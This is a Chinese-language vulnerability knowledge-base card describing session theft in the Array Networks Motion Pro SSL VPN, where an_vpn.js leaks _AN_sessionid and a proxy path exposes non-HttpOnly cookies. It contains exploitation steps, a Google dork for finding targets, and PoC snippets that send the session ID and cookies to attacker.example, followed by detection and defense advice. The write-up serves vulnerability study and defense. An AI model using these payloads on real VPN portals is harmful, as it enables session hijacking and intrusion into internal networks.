---
id: web-generic-auth-array-motionpro-sslvpn-js-sessionid-prx-same-origin
title: Array Networks Motion Pro SSL VPN 会话盗用：an_vpn.js 跨站引入泄露 _AN_sessionid，/prx/000/http 反向代理让任意页面以 VPN 同源读取非 HttpOnly cookie
type: scenario
domain: web
path: web/generic/auth
technique: sslvpn-js-sessionid-leak-proxy-origin-collapse
tags:
- web
- auth
- session-hijack
- sslvpn
- script-inclusion
- cross-origin
- cookie
- reverse-proxy
- credential-leak
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1186
  verified_at: '2026-12-13T20:30:08+08:00'
  notes: 已对照原文与4张图核对：an_vpn.js 内嵌 _AN_sessionid/_AN_username（图01）、跨站 script 引入后 alert 读出会话（图02/03）、prx/000/http 代理页以 VPN 域同源渲染并可读非 HttpOnly cookie、代理请求携带 vpn_auto/role_names/username（图04）均与原文一致；原文未给受影响版本，保持为空；进入内网仅为文章断言无重放截图，卡内已注明边界，PoC 未复现
url: /docs/web/generic/auth/web-generic-auth-array-motionpro-sslvpn-js-sessionid-prx-same-origin/
draft: false
kb_aliases:
- Motion Pro 漏洞
- Array Networks SSL VPN 会话盗用
- an_vpn.js 泄露 sessionid
- _AN_sessionid
- /prx/000/http 代理
- SSL VPN 会话劫持
- ANsession cookie
---

## 一句话结论

Array Networks Motion Pro SSL VPN 门户会把当前会话的 `sessionid` 与用户名以全局变量形式写进经代理路径下发的 `an_vpn.js`（`var _AN_sessionid = "..."`），任意网站用 `<script src="https://<vpn>/prx/000/http/localh/an_vpn.js">` 就能在受害者已登录的浏览器里加载它并读取 `window._AN_sessionid`；同时 `/prx/000/http/<host>/<path>` 反向代理会把目标页面内容以 VPN 域同源方式渲染、且 VPN 域 cookie（`ANsession...`、`username`、`role_names`）未设 HttpOnly，代理页或被代理的页面可读写这些 cookie，从而盗取 VPN 会话进入内网。

## 原理

- **会话凭据被写进静态脚本**：Motion Pro 门户在登录后生成的 `an_vpn.js` 中包含 `var _AN_sessionid = "<会话ID>"`、`var _AN_username = "<用户名>"`、`_AN_vsite_name/ip/port` 等变量（用于客户端组件建立隧道）。该脚本没有按调用方隔离数据，而是把当前会话信息直接暴露给任何加载它的页面。
- **跨站 script 引入的读取方式**：浏览器对 `<script src>` 不做同源限制，脚本在**引用页面**的上下文执行；脚本里的 `var _AN_sessionid` 成为攻击者页面的全局变量。攻击者页面只需 `alert(window._AN_sessionid)` 或把它拼进图片/GET 外带即可拿到会话 ID。这本质与 JSONP 劫持同源缺陷相同——把“数据交给谁”交由调用页面决定。
- **prx 反向代理导致同源塌陷**：门户以 `https://<vpn>/prx/000/http/<host:port>/<path>` 的形式代理访问任意内网/外部站点，返回内容被拼接在门户模板之后、以 **VPN 域名**作为来源渲染。于是被代理页面的 JavaScript 与门户同源，可以直接读 `document.cookie`——而 `ANsession...` 等 cookie 未设 HttpOnly（截图中 HttpOnly 列为空），会话 cookie 可被脚本读出并外带。
- **VPN cookie 还会随代理请求发给目标站**：门户代理在向目标页面发起请求时携带了 VPN 域下的 `vpn_auto`、`role_names`、`username` 等 cookie（抓包可见），意味着被代理的第三方站点/其日志也能看到部分会话信息，扩大泄露面。
- **为什么构成会话盗用**：`ANsession...` 是 VPN 的会话凭据；攻击者拿到后可在自己浏览器中为该 VPN 域设置同名 cookie 并访问门户及经 VPN 可达的内网资源。文章描述两类方式均“可实现 session 盗用，从而进入内网”，前提是会话未与其它强绑定因素（IP、设备指纹）强制关联。
- **指纹**：Google dork `inurl:prx/000/http` 可批量发现使用该代理路径的 Motion Pro 门户（文章以该 dork 统计影响面）。

## 触发条件

- 目标使用 Array Networks Motion Pro SSL VPN，门户路径含 `/prx/000/http/`，且 `an_vpn.js` 可经代理路径直接访问、内容含当前会话的 `_AN_sessionid`。
- 受害者已在 VPN 登录；攻击者能向其投递恶意页面或让其访问被代理的恶意 URL。
- 跨站 script 请求能携带 VPN cookie（旧浏览器或 SameSite=None；若为 SameSite=Lax/Strict，跨站引入可能只拿到未登录内容，此时改用 prx 同源代理向量）。
- VPN 域 cookie 非 HttpOnly，且会话可被重放（未强绑定 IP/设备）。

## 利用步骤

1. 指纹确认：目标存在 `/prx/000/http/` 代理路径；登录后访问 `https://<vpn>/prx/000/http/localh/an_vpn.js`，确认返回内容含 `_AN_sessionid`/`_AN_username`。
2. 跨站读取向量：在攻击者页面放置 `<script src="https://<vpn>/prx/000/http/localh/an_vpn.js"></script>`，随后用 JS 读取 `window._AN_sessionid` 并外带；受害者在已登录状态下访问该页面即泄露。
3. 同源代理向量：让受害者访问 `https://<vpn>/prx/000/http/<attacker-host>/evil.html`（若代理允许任意 host），页面以 VPN 同源执行，可直接读取 `document.cookie` 中的 `ANsession...`；也可代理一个含 XSS 的内网站点，以同样的同源方式取 cookie。
4. 重放：在攻击者浏览器中为 VPN 域设置窃得的 `ANsession...` cookie（必要时同时设置 `username`/`role_names`/`vpn_auto`），访问门户并浏览经 VPN 可达的内网资源，验证会话有效性。
5. 按授权范围记录泄露证据与外带请求。

## PoC

```html
<!-- 攻击者页面：跨站加载门户脚本并外带会话 ID -->
<script src="https://vpn.example.net/prx/000/http/localh/an_vpn.js"></script>
<script>
  new Image().src = "https://attacker.example/?" + encodeURIComponent(window._AN_sessionid);
</script>
```

```text
# 代理同源向量（页面以 VPN 域渲染，可直接读非 HttpOnly cookie）
https://vpn.example.net/prx/000/http/attacker.example/evil.html
# evil.html 中：new Image().src="https://attacker.example/?"+encodeURIComponent(document.cookie)
```

会话 cookie 形如 `ANsession<...>=<值>`，另有 `username`、`role_names`、`vpn_auto` 等同域 cookie；重放时将它们设置到 VPN 域即可。

## 变体与关联

- **同机制跨域脚本泄露**：[[web-generic-jsonp-hijack-script-credential-read-token-theft]]（JSONP 端点主动把会话数据交给调用页；本卡是门户自己把会话写进 JS 全局变量）。
- **SSL VPN 门户的其他攻击面**：门户代理路径既是同源塌陷点也是 SSRF/内网探测入口（可代理任意 `host:port`）；凭据泄露后可结合内网 Web 资源继续横向。
- **边界**：厂商修补后 `an_vpn.js` 不再内嵌 sessionid、cookie 加 HttpOnly/SameSite、或代理限制目标 host 时，对应向量失效；会话若绑定源 IP/设备指纹，窃得的 cookie 无法直接重放；文章未给出受影响版本与重放截图，结论以泄露 PoC 为主。

## 检测与防御

- **检测**：`an_vpn.js` 的响应体中出现会话 ID 类字符串；VPN 门户日志出现对 `/prx/000/http/` 下异常外部主机或 `localh` 路径的访问；`ANsession` cookie 在不同 IP/设备上复用；被代理目标站收到携带 VPN 域 cookie 的请求。
- **防御**：升级 Motion Pro 固件；`an_vpn.js` 不写入会话凭据（改为服务端校验的短期 token）；会话 cookie 设置 HttpOnly、Secure、SameSite；代理仅允许白名单目标 host 且去除发往目标的 VPN cookie；对 `/prx/000/http/` 访问做审计与告警。
